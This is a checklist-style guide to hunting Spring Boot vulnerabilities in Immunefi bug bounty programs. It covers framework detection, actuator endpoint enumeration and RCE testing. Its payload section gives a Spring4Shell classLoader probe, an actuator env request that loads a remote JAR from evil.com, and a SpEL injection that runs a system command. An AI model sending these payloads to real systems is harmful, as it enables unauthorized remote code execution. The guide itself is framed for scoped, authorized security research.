# Immunefi Spring Boot Bug Bounty Hunting Guide

## Strategy

1. **Find Web Application Bug Bounties on Immunefi**
   - Visit: https://immunefi.com/bug-bounty/
   - Filter by: "Web Application" or "API" vulnerabilities
   - Look for projects accepting "Critical" or "High" severity issues

2. **Identify Target URLs**
   - Extract main domain/subdomain from project description
   - Check if they have public-facing APIs or admin panels
   - Look for subdomains: api.*, admin.*, app.*, dashboard.*

3. **Test for Spring Boot Framework**
   - Look for whitelabel error pages
   - Check for actuator endpoints
   - Analyze error messages and headers
   - Test for Spring Boot JSON error format

4. **Test for RCE Vulnerabilities**
   - Spring4Shell (CVE-2022-22965)
   - Actuator env + refresh chain
   - SpEL injection
   - ClassLoader manipulation

## Testing Checklist

### Phase 1: Framework Detection
- [ ] Check for `/actuator` endpoint
- [ ] Test for whitelabel error pages
- [ ] Analyze error responses for Spring Boot patterns
- [ ] Check HTTP headers for Spring Boot indicators
- [ ] Look for `/actuator/env`, `/actuator/health`, `/actuator/info`

### Phase 2: Endpoint Discovery
- [ ] Enumerate actuator endpoints
- [ ] Check for custom actuator paths (`/management/*`, `/monitoring/*`)
- [ ] Test alternative paths (`/api/actuator/*`, `/api/*/actuator/*`)
- [ ] Look for Spring Cloud Gateway actuator endpoints

### Phase 3: Vulnerability Testing
- [ ] Test Spring4Shell payloads (if vulnerable version)
- [ ] Test actuator env modification
- [ ] Test actuator refresh trigger
- [ ] Test SpEL injection vectors
- [ ] Test deserialization vulnerabilities

### Phase 4: Authentication Bypass
- [ ] Test for IDOR vulnerabilities
- [ ] Test for missing authentication on endpoints
- [ ] Test for weak authentication mechanisms
- [ ] Look for default credentials

## Payloads to Test

### Spring4Shell Detection
```
POST /endpoint HTTP/1.1
Content-Type: application/x-www-form-urlencoded

class.module.classLoader.resources.context.parent.pipeline.first.pattern=test
```

### Actuator Env Modification
```
POST /actuator/env HTTP/1.1
Content-Type: application/json

{"name":"spring.cloud.bootstrap.location","value":"http://evil.com/payload.jar"}
```

### Actuator Refresh
```
POST /actuator/refresh HTTP/1.1
Content-Type: application/json

{}
```

### SpEL Injection
```
POST /endpoint HTTP/1.1
Content-Type: application/json

{"name":"test","value":"${T(java.lang.Runtime).getRuntime().exec('id')}"}
```

## Important Notes

- **Always check scope**: Only test within authorized scope
- **Respect rate limits**: Don't overload servers
- **Document findings**: Take screenshots and save responses
- **Report responsibly**: Follow Immunefi's reporting guidelines
- **Test ethically**: Don't cause damage or data loss

## Tools Needed

- curl / httpx for HTTP requests
- Burp Suite for detailed analysis
- Browser DevTools for manual inspection
- Custom scripts for automation (within scope)

